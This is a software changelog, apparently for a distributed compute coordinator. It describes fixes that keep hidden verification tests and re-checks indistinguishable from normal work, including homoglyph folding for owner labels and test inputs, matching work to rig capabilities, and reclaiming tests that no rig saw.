- **Where it applies:** operator health (`hidden_test_grids`: `open`, `off_work_grid`, the setting names, and a warning naming them) and the blend check (`blend-check-v1`): `POST /v1/challenges` with `blend_check: true`, which `challenge_pool issue` and `issue-leads` send by default, refuses such a test (`409`, nothing queued) and the pool keeps it. Neither says the values, the step or which test.
- **How often it's wrong:** random normal seeds almost never share a step: 20 of them all even or all odd by chance is about 1 in 500,000. In 4,000 simulated trials with random seeds 1-1000, no test drawn the same way was flagged; with even normal seeds, every odd test seed was.
- **Proof:** `tests/test_test_grid.py` (19 tests), **16 fail on the old code** (the other 3: the leak replay, which must still leak; a few-values setting, which is the older warning's; and the check-and-warning agreement property, which holds trivially when neither exists). Also: grids that don't start at 0 (odd seeds), steps of 8, 5 and 1000 on `max_tokens`, `timeout_s` and `seed`, 19 normal jobs too few and 20 enough, a value both far outside and off the grid named by both rules, only open tests and only the newest normal work counting, and no values or test ids in the warning. 10 deliberate breaks of the new code, all caught.
- **Limits:** a warning and a pre-send check, not a fix: the coordinator can't change a test's seed without changing its right answer, so you write tests the way normal work draws its numbers. Patterns other than a fixed step (seeds that are always perfect squares, or never repeat a digit) still aren't caught (seeds that always end in 7 are a step of 10, so they are), and neither are the prompt's wording, language and topic (the template around it since 0.5.105: `test-frame-v1`, above). Nothing in the ledger layout changed. Software only, nothing ran on a GPU.

## Implemented: look-alike letters from other alphabets in hidden tests (0.5.103, `input-fingerprint-v2`)

Tested in software only. Forty-ninth pass of the "code audit" item; threat model #11 (a rig that recognises a hidden test answers it honestly and cheats elsewhere). Follows the limit `input-fingerprint-v1` (0.5.39) wrote down: "look-alike letters from other alphabets aren't caught".

- **Shown before the fix** (in-process coordinator): after a ledger copy revealed the hidden test `SECRET-CHALLENGE-name-a-ship`, the same text with a Cyrillic `а` (U+0430) and `е` swapped in was queued as a fresh hidden test (`200`). It reads the same on screen, so a rig that remembers the question would know it's a test. The same for Cyrillic or Greek capitals, `ship` spelled entirely in Cyrillic, Greek small letters and a Latin dotless `ı`. Operator health counted `Name a ketch` and its Cyrillic twin as two inputs, and the private pool took a test plus its Cyrillic and Greek twins.
- **The rule** (`app/tasks.py`, `LOOKALIKE_LETTERS`): after NFKC and case folding, 47 clear look-alike letters (Cyrillic, Greek, Armenian, and Latin letters outside ASCII like dotless `ı` and script `ɡ`) become the Latin letter they look like. Folding after case folding means each letter folds the same way in capitals and small letters, so a Russian or Greek question still matches itself in capitals (`ΝΑΙ` = `ναι`). Where a letter's capital and small form look like different Latin letters (Greek nu: `N`/`v`), the capital wins. **Not folded, on purpose:** Latin letters into each other and digits into letters (`corn`/`com`, `lid`/`iid`, `10`/`lO` are real, different questions), and accented letters (`año` is not `ano`).
- **Where it applies:** the coordinator's near-copy refusal (`409`, now "...or in look-alike letters from another alphabet, from one that..."; never says which test or what it held), operator health (`hidden_test_reuse.fingerprint: input-fingerprint-v2`, `retired_inputs` and the shared-input warning), and `challenge_pool add`. The coordinator works the fingerprint out again from every stored payload, so tests created before this version are covered.
- **Old pool files:** a used record keeps only a fingerprint, not the input, so records written before 0.5.103 hold a v1 fingerprint that can't be recomputed. The pool now checks each new test under both rules (`tasks.input_fingerprints`), so plain near copies of those (case, spacing) are still skipped; a look-alike-letter copy of one of those old used tests is only caught by the coordinator (once a ledger copy has revealed it).
- **Proof:** `tests/test_lookalike_alphabets.py` (18 tests); 16 fail on the old code (the other 2 check that different Russian, Greek and Latin questions stay different). Two older tests updated on purpose: they compared the health block, whose `fingerprint` label is now `input-fingerprint-v2`. 16 deliberate breakages of the new code: 15 caught; the 16th removed a rule-name check that a second check already made, so the duplicate was deleted.
- **Limits:** rewording, translation and same-alphabet tricks (`0` for `O`, `rn` for `m`) are still not caught. The table lists clear look-alikes only; rarer ones (Cherokee, mathematical letters NFKC doesn't fold, combining-mark tricks that change the letter) aren't in it. Software only.

## Implemented: look-alike characters in owner labels and rig ids (0.5.102, `owner-name-v2`)

Tested in software only. Forty-eighth pass of the "code audit" item, following the limit `owner-name-v1` (0.5.79) wrote down: **does "one owner never checks itself" survive a zero typed for an o?**

- **Shown before the fix** (in-process coordinator): codes for owner `bob` and owner `b0b` gave two rigs the coordinator treated as different people; the `b0b` rig was handed the hidden re-run of the `bob` rig's AI result (`200`), its agreeing answer marked it `confirmed`, and the consistency check saw nothing. The same for `alice`/`a1ice`/`AIice`, `mike`/`rnike`, `will`/`vvill`. A new rig could register as `rig-0` beside `rig-o`, or `RIG-I` / `rig-l` beside `rig-1`. Aiming a hidden test at owner `b0b` said "no rig has that owner label" with no "did you mean 'bob'?".
- **The rule** (`app/owners.py`): `owner_key` and `worker_key` now also fold look-alike characters after lower-casing: `0`->`o`, `1` and `i`->`l`, then `rn`->`m` and `vv`->`w`. The existing refusals use those keys, so `b0b` next to `bob` is `422` ("only case, . _ - or look-alikes like 0/o 1/l rn/m differ; use exactly that name if it's the same person"), `rig-l` next to `rig-1` is `409` at registration (the code stays unused), and `target_owner: "b0b"` gets "did you mean 'bob'?". Left apart on purpose: `5`/`s`, `8`/`b`, `2`/`z` (alike only in capitals, and `rig-8` beside `rig-b` is a normal pair) and digit order (`rig-10` and `rig-01` stay different).
- **Older ledgers:** rows written before the rule aren't changed or merged. `GET /v1/operator/health` has a new `lookalike_names` block (owner groups and rig-id groups that read as each other, at most 20 of each, `owners_total`/`workers_total` when there are more) and a warning, because look-alike owners already in the ledger still count as two people for the same-owner rule. The fix is yours: if they're one person, revoke and re-enroll under one label.
- **Proof:** `tests/test_owner_lookalike_chars.py` (30 tests); 23 fail on the old code (the other 7 check that clearly different names, like `bob`/`rob` and `rig-10`/`rig-01`, and numbered rigs `rig-1` to `rig-12` beside `rig-a` to `rig-f`, are still allowed). Two `owner-name-v1` tests updated on purpose: the key value itself changed (`bobsmith` -> `bobsmlth`), and the refusal message, which now names the look-alikes, may be up to 260 characters instead of 200. 18 deliberate breakages of the new code: 17 caught; the 18th (mapping `m` to `rn` before `rn` is mapped back to `m`) gives the same key for every name, so there is nothing to catch.
- **Limits:** spelling variants are pointed out but not refused (since 0.5.120, `owner-near-v1`, see below) and one person under two real names is still not caught; labels are only as good as the operator's hand-out. Letters from other alphabets can't be used at all (labels and ids are plain ASCII). A rare honest pair like `rig-l` and `rig-1` now needs a different name.

## Implemented: a shared ledger copy doesn't retire a hidden test no rig saw (0.5.101, `unseen-not-revealed-v1`)

Tested in software, through the real app, the real pool tool and the real copy export. Forty-seventh pass of the "code audit" item; threat model #11 (every test should be fresh, and only tests a rig has seen are spent). Follows 0.5.100.

- **Found (old tree, in-process):** `test-reuse-v2` refuses, as a new hidden test, the input of *any* hidden test from a period a ledger copy covers, because the copy shows which jobs were tests and a rig remembers the inputs it ran. A test aimed at wk-a expired unseen after wk-a restarted without llama-cli; `challenge_pool reclaim` put it back; then the period was shared with `ledger_copy export` (what the 7-day logbook routine does). The next `challenge_pool issue` got `409` ("this exact input was already a hidden test in a period a ledger copy covers") and retired the test for good. So 0.5.100's put-back was undone by the ordinary publishing step, and the real model answer was lost after all. Operator health also counted that input in `retired_inputs`.
- **Why it's safe to keep it:** no rig ever ran it (never leased, 0 attempts), and a copy blanks every payload and replaces its hash with an HMAC under a key that is thrown away, so the copy says only "job X was a test", not what it asked.
- **Now:** a hidden test counts as revealed only if some rig could have seen it. One that ended `expired` with `attempts` 0, no `worker_id` and no `job_leased` event in its trail is left out of the exact-input check, the near-copy check and operator health's `retired_inputs`. Any other end (answered, rejected, failed, expired after a lease, an odd trail with attempts above 0 or a rig named) still counts. If the same input was sent again and a rig took it in a shared period, it is retired as before.
- **Operator health** (`hidden_test_reuse`) adds `unseen_rule: unseen-not-revealed-v1` and `unseen_not_retired` (inputs in a shared period that no rig ever saw and that therefore stay usable).
- **What didn't change:** the ledger layout and format, the copy itself, points, anything a rig sees, the pool tool.
- **Proof:** `tests/test_unseen_not_revealed.py` (11 tests), **4 fail on the old code** (the replay: `issued: []`, `retired: 1`; the direct `409`; the health counts); the other 7 check what must stay refused (taken then let go, answered, a near copy of a seen test, an input seen once and unseen once, odd trails with a lease event, attempts or a rig named, a `failed` end). One older test (`test_hidden_test_reuse.py`) updated on purpose for the two new health fields. I broke the new code 14 ways on purpose: **9 caught at first**; the misses (no attempts check, no rig check, `attempts <= 1`, a lease event of *another* job counting, tests made after the copy counted) each got a test; now 14 of 14.
- **Limits:** it trusts the ledger's own record of leases (the coordinator writes it). A copy still shows that an unseen job was a test, as before; it just no longer costs the input. Software only; nothing ran on a GPU.

## Implemented: hidden tests that expired before any rig took them go back in the pool (0.5.100, `reclaim-unseen-v1`)

Tested in software, through the real app and the real pool tool. Forty-sixth pass of the "code audit" item; threat model #1, #8 and #11 (aimed tests should reach their rig, and every test should be fresh). Follows 0.5.99's limit.

- **Found (old tree, in-process, real pool tool):** `aim-fit-v1` judges the rigs when a test is sent. A test aimed at wk-a was issued while wk-a could run it; wk-a then restarted without llama-cli, so (`rig-fit-v1`) it was never handed the test. At its deadline the public job page read `expired`, `attempts: 0`, no `job_leased` event: no rig had ever seen it. The pool still counted it used (`used: {"issued": 1}`) and its input and answer were gone from the pool file, so a real model answer (which needs the rig and the pinned file to make) was lost for nothing. The same happens to a first-come test nobody asked for before its deadline.
- **Now, `issue` keeps a copy:** when the coordinator confirms a test, its used record keeps the test (`kept_until_seen`) in the same owner-only pool file, until its fate is known.
- **`reclaim` learns the fate:** `python -m app.challenge_pool reclaim --pool FILE --url URL [--dry-run]` reads the public `GET /v1/jobs/{id}` page of each issued test that still has a copy.
  - **Put back** only when the page clearly says no rig ever had it: `status` `expired`, `attempts` exactly the integer 0, no `job_leased` event, no `worker_id`, and every event shown (`events_total` not more than the list). The record is marked `reclaimed`; the test is ready again and `issue` treats it like any other (it is still checked against the pinned model file, the blend check and ledger copies that may have revealed it since; since 0.5.101 a copy only counts as revealing it if some rig took one of its sends).
  - **Copy deleted** for any other end (accepted, rejected, failed, expired after a lease): a rig had it, so it is never sent again.
  - **Nothing changes** while it is still queued or leased, when the coordinator doesn't show it (`404`: held until its own second, or another ledger), or when the reply is odd (wrong types, not JSON, too deep). An error status or a lost connection stops the run and leaves the rest as it was. `429` is retried with `Retry-After`. At most 200 checks per run.
  - **No operator token is sent**: the job pages are public. The same URL rule as `issue` still applies (https, or http on this machine), because the job ids say which jobs were tests. It prints job ids and counts only, never an input or answer, through the terminal-safe printer.
- **`status`** counts `reclaim.put_back` and `reclaim.fate_unknown` (issued tests whose fate isn't known yet), and put-back tests no longer count as used.
- **What didn't change:** the coordinator, the ledger layout and format, points, anything a rig sees. Tests issued before 0.5.100 have no copy; `reclaim` only counts them.
- **Proof:** `tests/test_reclaim_unseen.py` (44 tests), **all fail on the old code** (the command is new; the replay of the bug also fails on behaviour: the pool said 1 ready, now 2). I broke the new code 18 ways on purpose (dropped the attempts, lease, worker, event-count or known-status check; ignored `--dry-run`; kept the copy of a test a rig took; accepted `False` as 0; stopped at the first held test; went on after losing contact; didn't keep the copy; counted put-back tests as used; no 429 retry; treated a 500 as fine; didn't mark the record; added a test twice; `status` not counting unknown fates): **5 slipped through at first** (a `False` attempts count, an unknown status word, stopping at a held test, going on after losing contact, a test already back in the pool), each got its own test, and one check that could never matter (`attempts < 0`) was removed. Now 18 of 18.
- **Limits:** it trusts the coordinator's account of whether a rig took the test (it already trusts the coordinator to hand out tests). A coordinator that has never heard of a job (a new ledger) leaves that copy in the pool file for good; `status` counts it. Software only; nothing ran on a GPU.

## Implemented: an aimed hidden test none of its rigs can run is refused (0.5.99, `aim-fit-v1`)

Tested in software, through the real app and the real pool tool. Forty-fifth pass of the "code audit" item; threat model #1, #8 (aimed tests must actually reach the rig they're meant to check). Follows 0.5.98.

- **Found (old tree, in-process, real pool tool):** since `rig-fit-v1` a rig is only handed work it said it can run, but an *aimed* hidden test was still queued when none of the rigs it was aimed at could run it. An AI test aimed at a rig without llama-cli (`challenge_pool issue --worker wk-a`): the tool printed "Issued 1", the rig asked five times and got nothing, the test expired at its deadline (no event names anyone), and the pool had already crossed it off. One real model answer (which needs the rig and the pinned file to make) was lost, and the operator believed that rig had been tested. Same for a person or a tier whose rigs are all demo-only, and for rigs that last reported another model file.
- **Now:** before queuing an aimed test, `POST /v1/challenges` counts the rigs it could go to and how many can run it (task type registered, and the test's model file among the files they last reported). A named rig counts while it isn't revoked; a person's rigs count while they aren't revoked, active or not (a quiet one may come back); a tier counts its active rigs now, like the pick does. A rig whose files aren't known yet (older worker, or none asked since a restart) counts as able. If rigs are aimed at but **none** can run it: `409`, nothing queued, no event written, and the reply says how many failed which way (`no_task_type`, `other_model_file`), never names a rig or repeats the test. Accepted aimed tests get `aim_fit: {aimed, can_run, no_task_type, other_model_file}` in the reply; first-come tests are unchanged (`aim_fit: null`; they wait for any rig, like normal work).
- **The pool tool:** `issue` puts a refused test back, skips that task type for the rest of the run (one refusal per type), and tries the other types in the pool, so `--worker` a demo-only rig sends a demo test instead. The output says which types were kept back. `issue-leads` tries the lead's next task type, or lists the lead under "skipped" with the reason, and goes on to the next lead.
- **Operator health:** the "aimed hidden test(s) waiting for a rig" warning now also names this cause (a test queued while the rig could run it, then the rig restarted without llama-cli or moved files).
- **Nothing reaches rigs:** the refusal is operator-only and creates nothing, so rigs see no difference.
- **Proof:** `tests/test_aim_fit.py` (20 tests), **19 fail on the old code** (some only because the reply's `aim_fit` field is new; the bug replay, the refusals, the pool's put-back and the lead follow-up fail on behaviour). The one that passes checks what must not change (a rig whose files aren't known yet still gets an aimed test). One `rig-fit-v1` test changed on purpose: it aimed a test at a rig already on another file and checked it waited; it now queues the test first, then moves the rig. I broke the new code 14 ways on purpose; 14 caught.
- **Limits:** it judges the rigs at the moment the test is sent. A rig that drops llama-cli or moves files *after* its test was queued still leaves the test waiting until its deadline (health warns). The task types and files are each rig's own claim. Software only; nothing ran on a GPU.

## Implemented: work only goes to rigs that said they can run it (0.5.98, `rig-fit-v1`)

Tested in software, through the real app and the real worker check. Forty-fourth pass of the "code audit" item; threat model #4 (follow-through counts must not mark honest rigs). Follows 0.5.97's last limit.

- **Found (old tree, in-process):** every worker tells the coordinator which task types it can run when it starts (`capabilities`, from `demo_worker.supported_tasks()`: no llama-cli means no `llm:generate`). The coordinator stored that list and **never read it**. A rig without llama-cli was handed AI jobs first-come and was picked at random to re-check other rigs' AI results; its worker refused ("unsupported task type"), the lease ran out, and audit follow-through read `dropped: 1` against an honest rig. Same for a rig still on the old model file after a re-pin (0.5.97's open limit): it was handed new-file jobs and re-checks it had to refuse ("model pin mismatch"), with the same mark.
- **Now, the worker says which model files it has:** every `POST /v1/jobs/next` carries `pins=<sha256>,<sha256>` (the files pinned in the rig's own registry, re-read on every request so a re-pin on the rig counts at once; empty = none pinned or the registry can't be read). At most 16, each 64 lowercase hex characters; anything else is `422` before anything changes, and the reply never repeats what was sent. The coordinator keeps each rig's latest list **in memory only** (no ledger layout change, no format bump).
- **The coordinator matches every job to rigs that can run it:** first-come work, the random pick for re-checks and tie-breakers, hidden tests (first-come, aimed at a rig, a person or a tier) and the same-owner share all skip a rig whose task types don't include the job's, or whose last `pins` don't include the job's model file. A rig keeps getting the work it can run (a demo-only rig still gets demo jobs).
- **Picks made before the rig said so are taken back:** when a rig asks with a list that lacks a picked job's file, or re-registers without its task type, its waiting picks for those jobs are withdrawn with the private `audit_assignment_withdrawn` / `test_assignment_withdrawn` event (detail `rig-fit-v1`), which never counts as a drop, and someone else is picked. A test aimed at one rig by name waits until that rig can run it. A job a rig already holds is never taken back.
- **Older workers:** a rig that sends no `pins` (a worker from before 0.5.98, or none since the coordinator restarted) is matched on task type only, as before. An older coordinator ignores `pins`.
- **Same for every kind of job,** so what a rig is handed (or not) still says nothing about whether a job is a re-check or a test. A rig can't use its list to dodge only re-checks: it says what it has *before* seeing any job, and saying "no AI" means no AI work of any kind.
- **Operator health:** `rig_fit` lists active rigs `without_ai_task`, `on_other_model_file` (their last `pins` lack a file pinned on the coordinator now) and `pins_not_reported`, with a warning while any rig is on another model file.
- **Proof:** `tests/test_rig_fit.py` (34 tests), **28 fail on the old code** (the others check what must not change: older workers, a job a rig already holds, a refused list changing nothing, nothing written to the ledger file, a rig that fits keeping its pick). The test helpers now register test rigs with every task type, as a real worker with llama-cli does (the server default is still `demo:sha256` only); one backup test that registered a made-up `echo` task and then ran a demo job now registers `demo:sha256`. I broke the new code 17 ways on purpose; 17 caught.
- **Limits:** the list is what the rig *says*; the coordinator can't see its disk. A rig that claims a file it doesn't have is refused by its own worker and marked as before (that is the rig's own doing). After a coordinator restart, picks treat rigs as "files unknown" until each asks again (seconds, for a running worker). Software only; nothing ran on a GPU.

## Implemented: jobs made for an old model file are held back, not handed out (0.5.97, `stale-model-v1`)

Tested in software, through the real app and the real worker check. Forty-third pass of the "code audit" item; threat model #4 (follow-through counts must not mark honest rigs).

- **Found (old tree, in-process):** an AI job was done and picked for a re-check, then the operator re-pinned the model (`model_registry pin --replace`). The coordinator still handed the re-check, signed with the *old* file's hash, to the rig it had picked. That honest rig, already on the new file, refused it (`demo_worker.check_manifest`: "model pin mismatch"), its lease ran out, and audit follow-through counted a **dropped** re-check against it (`dropped: 1`), the same count operator health uses to flag rigs that skip checks they don't like. The next pick got the same job and the same mark. Normal work made before the re-pin jammed the queue the same way: every rig took the oldest job first, refused it and waited out the lease.
- **Now:** before handing out or assigning a job, the coordinator compares its signed model hash with the file pinned in its own registry now (the same comparison health already made, moved to `tasks.stale_model_checker`). A job made for another file, or for a model that isn't pinned any more, is **held back**: it stays queued, nobody is picked for it, and newer work goes out first. If it was already assigned, the pick is taken back with a private `audit_assignment_withdrawn` / `test_assignment_withdrawn` event that never counts as a drop. It expires at its own deadline (a re-check that expires leaves its original `unaudited`, as before), or goes out again if you pin the old file back.
- **Same for every kind:** normal work, re-checks, tie-breakers and hidden tests are held the same way, so being held back tells a rig nothing about what a job was. Jobs with no model (`demo:sha256`) are untouched. A job already leased before the re-pin can still be sent back as before.
- **Operator health:** `open_jobs_other_model` now says `held_back_by: stale-model-v1`, and the warning says queued ones are held back (no longer "rigs refuse them").
- **Proof:** `tests/test_stale_model.py` (14 tests), **9 fail on the old code** (the other 5 check what must not change: the original ends `unaudited`, pinning back lets the re-check run, a job leased before the re-pin still lands, no-model tasks, and the same owner's other card; that one needs the fix's other half and passes on the old code only because the old code hands the job to the first card instead). Two older tests changed on purpose: one claimed a re-check made after a re-pin (now read from the ledger, and the claim is checked to get nothing), and the health counts gained `held_back_by`. I broke the new code 12 ways on purpose; 12 caught.
- **Limits:** the coordinator only knows its own pin. A rig that hasn't moved to the new file yet still gets new-file jobs it must refuse, and a re-check it refuses still counts as a drop: move every rig to the new file soon after you re-pin (USER_TODO says how). A broken registry file on the coordinator holds back every AI job until it's fixed (health shows the count). Software only; nothing ran on a GPU.

## Implemented: the vouch-check follow-up aims at a lead's owner (0.5.95, `lead-owner-v1`)

Tested in software, through the real app. Follow-up to 0.5.94's last limit; threat model #3 and #11.

- **Why:** `challenge_pool issue-leads` aimed each lead's test at the lead rig *by name*. When the lead's owner runs another card, that card asks for work, gets nothing, and can later see on the public page that a job already existed: the same "passed over" tell that 0.5.93 and 0.5.94 closed for re-checks and `issue --owner`.
- **Vouch check:** each lead now also shows `other_active_rigs_of_owner` (the same person's other active, unrevoked cards), `owner_tests_waiting` (hidden tests aimed at that person with `target_owner` that one of their cards can still take, before the deadline) and `aim`: `owner:<label>` when the owner runs other cards, else `worker:<id>`. The report says `"lead_aim": "lead-owner-v1"`. A lead with a test waiting for it by name **or for its owner** is left out of `leads_to_test`, so a second run never sends the person another. `next_step` and the text view say which aim to use.
- **`issue-leads`:** aims at the owner (`target_owner`) when the lead's `aim` says so; **one test per person per run** (their other leads are listed as covered by it). `--by-name` keeps the old aim (and the tool then warns that the owner's other cards can spot it). A coordinator whose vouch check has no `lead_aim` (before 0.5.95) always gets the by-name aim, because it doesn't count owner-aimed tests and would list the lead again on every run. An owner label from the coordinator that isn't a plain label (1-64 letters, digits, `. _ -`) means "by name"; it is never sent or printed. A card count that isn't a whole number 0-10,000 is refused before anything is sent. The tool also reports when the coordinator didn't echo the aim.
- **Still true:** a lead counts as checked only once *it* passes a hidden test. If the owner's other card takes the test aimed at the owner, the lead stays unchecked and the next run aims another test at the owner (a test). No change to the ledger layout or format, points or who audits whom.
- **Proof:** `tests/test_lead_owner.py` (29 tests), **25 fail on the old code** (the 3 that pass there are refusal and fallback checks the old tool already met by never aiming at owners; the 29th was added after a deliberate breakage got through). I broke the new code 13 ways on purpose: 12 caught at first; the miss (a revoked sibling card still counted as "another card") got its own test; now 13 of 13. Software only; leads need confirmed AI jobs, so this hasn't run against real rigs.
- **Limits:** rigs of *different* owners comparing notes can still spot any reserved job (a ring under several names, #2). With `--by-name` the owner's other cards can still spot it (warned).

## Implemented: aim a hidden test at a person, not one rig (0.5.94, `owner-aim-v1`, ledger format 3)

Tested in software, through the real app. Follow-up to 0.5.93's limit; threat model #1, #8 and #11.

- **Why:** since 0.5.93 a re-check or a tier-aimed test is shared among one person's cards, so none of them sees itself passed over. A test aimed at one rig *by name* couldn't be shared (the operator chose that rig), so the owner's other card still could: in the same replay as 0.5.93 (four rigs, two of them one person's), aimed by name at one of the two cards, it still flags tests and never normal work (`tests/test_owner_aim.py` keeps that as a test so the limit stays known).
- **New:** `POST /v1/challenges` takes `"target_owner": "<owner label>"` (same shape as an enrollment's owner; saved in lower case as `owner:<label>`). It goes to a random active, unrevoked rig of that person; any of their other eligible rigs may take it in the pick's place (`sibling-share-v1`). The pick's turn lasts `AUDIT_ASSIGN_SECONDS` like a tier aim. Unknown label `404` (a look-alike label is named: "did you mean 'bob-smith'?"), every rig revoked `409`, more than one kind of aim `422`. The reply's `target` says `owner:<label>` and `siblings` is `null` (nothing to warn about). `challenge_pool issue --owner LABEL` sends it; the named-aim warning now suggests `--owner`; and the tool counts `aim_not_confirmed` when the coordinator's reply doesn't echo the aim (a coordinator from before 0.5.94 silently ignores `target_owner` and queues the test first-come).
- **Ledger format 3.** No table changed, but `jobs.target` can now hold a value older code can't read. Shown with the 0.5.93 code on a ledger holding one owner-aimed test (its format number set back to 2 so it would open): the person's other card got `ValueError: bad target 'owner:pat'` on its next "give me a job" request at once, and every rig did once the first pick's turn ran out. So the format number goes to 3 (layout fingerprint unchanged) and 0.5.93 code refuses the ledger (`LedgerTooNew`) instead. Opening a format-2 ledger with this code upgrades it in one step and writes `ledger_format_upgraded` (2 → 3).
- **New consistency check:** an owner-aimed test taken by a rig of another owner.
- **Ledger copies** already drop every `target`, so an owner label in a target never reaches a shared copy.
- **Proof:** `tests/test_owner_aim.py` (29 tests): **26 fail on the old code**; the 3 that pass there are the two owner replays (the old code ignores `target_owner` and sends the test first-come, which can't be spotted this way either) and the named-aim replay that documents the remaining leak. With the fix, the replay aimed at the person flags **0** tests on both seeds; normal work still 0. I broke the new code 16 ways on purpose; 14 were caught at first, and the 2 misses (an owner match that minds letter case, which only labels written before 0.5.79 can show, and a pick whose turn lasts to the deadline instead of `AUDIT_ASSIGN_SECONDS`) got their own tests, so now **16 of 16**.
- **Limits:** a test aimed at a person can still be spotted by rigs of *other* owners comparing notes (a ring under several names, #2), same as every re-check. A named aim is still possible and still spottable by the owner's other cards; the reply and the pool tool say so. The vouch-check follow-up (`issue-leads`) aimed at the lead rig by name until 0.5.95 (`lead-owner-v1`, above). Older versions (0.5.67 and before) don't read the format number at all. Software only; nothing ran on a GPU.

## Implemented: one person's cards no longer see themselves passed over (0.5.93, `sibling-share-v1`)

Tested in software, through the real app. Forty-first pass of the "code audit" item. Threat model #4, #5 and #11.

- **Found (old tree, in-process coordinator):** normal work goes to whoever asks first. A re-check, a tie-breaker or an aimed hidden test is handed to one rig and waits for it; any other rig that asks meanwhile gets `404 no queued jobs` or a newer job. Every job's public page shows the second it was made (`job_created`). So a person running two cards can compare notes afterwards: "my other card asked after this job was made and got nothing" can only happen to a reserved job. Replays with four rigs (two of them one person's), normal work every 5-40 s, rigs busy 5-50 s, idle rigs asking every 5 s: tests aimed at one of the two cards by name were flagged **14 of 39** and **14 of 35** (six simulated hours, two seeds), tests aimed at the `new` tier **3 of 8** and **2 of 13** (90 minutes), normal work **0 of about 550**: the tell is never wrong when it fires.
- **Fix (`Ledger._sibling_share`, called from `_claim`):** when a rig asks and a job waiting for another rig *of the same owner* is older than anything else it could take, and the asking rig is itself eligible by the same rule that made the first pick (not excluded, in the same `trusted-first` pool, in the aimed tier), it takes the job. A private assignment event records `sibling-share-v1 from=<first pick>`; the consistency checks see a normal assignment. `audit_follow_through` gains `shared`: the first pick isn't blamed for a job its owner did. The random pick already chose that owner, so their chance of each job is unchanged and polling faster still wins nothing (#4). Newer normal work never jumps ahead of a shared job, and older work still comes first.
- **Not shared:** a test aimed at one rig by name (the operator chose that rig). `POST /v1/challenges` now replies `"siblings": {"rule": "sibling-share-v1", "other_active_rigs_of_owner": N, "note": ...}` for such a test (`null` otherwise), and `challenge_pool issue` prints a warning when N > 0, suggesting a tier aim or a first-come test instead.
- **Proof:** the same tier-aimed replay now flags **0 of 10** and **0 of 13** (normal work still 0). `tests/test_sibling_share.py` (13 tests), **8 fail on the old code**; the other 5 check what must not change (another owner's rig still can't take it, the owner's own work still never reaches the owner, older work first, a struck sibling can't stand in under `trusted-first`, a sibling outside the aimed tier can't). 13 deliberate breakages, **12 caught**; the miss (removing the "never share a named aim" line) is a duplicate guard, since a named aim lists only that rig as eligible anyway.
- **Limits:** rigs of *different* owners who compare notes can still see it (a ring under several names, #2). A sibling outside the aimed tier or the `trusted-first` pool is still passed over (seen in the replay once a card passed 5 checks and left `new`). Aiming a test at a person rather than one rig would need a new kind of `target` that older code can't read, so a ledger format change: listed as the next step in TASKS. No ledger layout change, no new setting. Software only, nothing ran on a GPU.

## Implemented: hidden tests' points look like normal work (0.5.92, `test-points-v1`)

Tested in software, through the real app. Fortieth pass of the "code audit" item. Threat model #11 (challenge leak).

- **Found (old tree, in-process coordinator, real `challenge_pool` code):** every job a rig takes carries its simulated `reward_points` in the signed job, before the rig runs anything. With `POINTS_TABLE` set every job of a type pays the table's number, but the table is off by default. Without it, whoever queues a job picks its points, and the private pool never sends any, so **every hidden test paid the default 1 point** while normal work paid whatever the submitter's script sent. The comment in `POST /v1/challenges` said "same points as normal work"; that was only true with a table. Replay: 30 normal `demo:sha256` jobs at 10 points, 10 tests from the pool in between, one rig doing everything: the tests paid 1, the work 10, so a rig calling "test" whenever a job paid something unusual was **right 40 of 40** (10 of 10 tests, no false alarm), and no warning fired. The 0.5.91 blend check didn't look at points either.
- **Fix (`main.challenge_points`, `Ledger.work_points`, `Ledger.test_points`):** with no table, a hidden test sent without `reward_points` copies the points of a random one of the newest 200 normal jobs of the same type (repeats kept, so common numbers come up as often as normal work pays them; hidden tests and re-checks are never copied). With no normal work of that type yet, the default 1 (the operator health page already warns that every job of such a type is a test). A number the operator sends is used as is; with a table, the table decides as before. The reply says `"points": {"rule": "test-points-v1", "points": N, "source": "copied-from-normal-work" | "as-asked" | "points-table" | "default-no-normal-work"}`.
- **Health and blend check:** operator health adds `hidden_test_points` (`open`, `unlike_work`, `work_jobs_compared`) and a warning when an open test (queued, leased or held) pays a number no recent normal job of its type pays (never the numbers or which tests). `blend_check: true` now also refuses such a test up front (`409 ... by: reward_points`, nothing queued). The pool sends no points, so its tests always copy them.
- **Proof:** `tests/test_test_points.py` (15 tests), **all 15 fail on the old code**. 14 deliberate breakages (copy turned off, always the newest job, operator's number ignored, table bypassed, blend check not given the points, warning off, table ignored, re-checks/tests copied, oldest jobs copied, finished tests counted, types with no work counted, blend check ignoring points two ways, other task types copied): **14 caught**. One older test (`test_test_spread.py`) relied on the random-number sequence: a normal job's 60 s lease could run out during a 60-600 s hold and the job came back; it now answers that job first.
- **Limits:** a test sent before any normal work of its type pays the default. Normal work's points can change after a test is queued (health keeps warning). `POINTS_TABLE` remains the cleaner answer, and it also stops a submitter from picking points (an owner decision in TASKS). No ledger layout change, no new setting. Software only, nothing ran on a GPU.

## Implemented: hidden tests checked before they are sent (0.5.91, `blend-check-v1`)

Tested in software, through the real app. Thirty-ninth pass of the "code audit" item. Threat model #11 (challenge leak).

- **Found (old tree, in-process coordinator):** the three warnings about hidden tests that stand out from normal work (`test-settings-v1`, `test-range-v1`, `test-length-v1`) only look at tests that are **already queued**. By the time operator health warns, every rig can already take the test. And `challenge_pool issue` sent whatever it drew from the pool without asking. Replay: 30 one-line normal questions of 20-90 characters, one 450-character test in the pool: `issue --count 1` queued it (1 open test), and only then did health warn.
- **Fix:** the three checks now run from one shared profile of the newest 200 normal jobs (`Ledger.work_profile`, `Ledger.stands_out`), so health and the new check can't drift apart. `POST /v1/challenges` takes `blend_check: true`: the checks run on the test's standard form *before* it is queued, after the answer check; if any fires, the answer is `409`, nothing is queued, and the message names what stands out (`prompt_chars`, `seed`, ...), never values or text. An accepted test's reply says `"blend_check": {"rule": "blend-check-v1", "checked": true}`. Off by default on the API, so older scripts keep working.
- **The pool tool:** `challenge_pool issue` and `issue-leads` send `blend_check: true` by default (`--no-blend-check` to skip). A refused test goes back in the pool (not used up), is listed with what gave it away, and the next ready test is tried instead, up to 20 refusals per run. If nothing in the pool blends in, it says so ("add tests that look like normal work, or wait for more normal work"). If a coordinator accepts a test without confirming the check (an older one ignores the field), the tool says how many went out unchecked. `issue-leads` skips a lead with "no ready ... test blends in" when that's why.
- **Proof:** `tests/test_blend_check.py` (19 tests), **15 fail on the old code** (the other 4 check what must not change: the answer check still comes first, the operator token is still needed, too little normal work still lets a test through, the leads tool passes `--no-blend-check` on). Also: for 60 random tests the check refuses exactly the ones health would flag once queued. 16 deliberate breakages, **16 caught**.
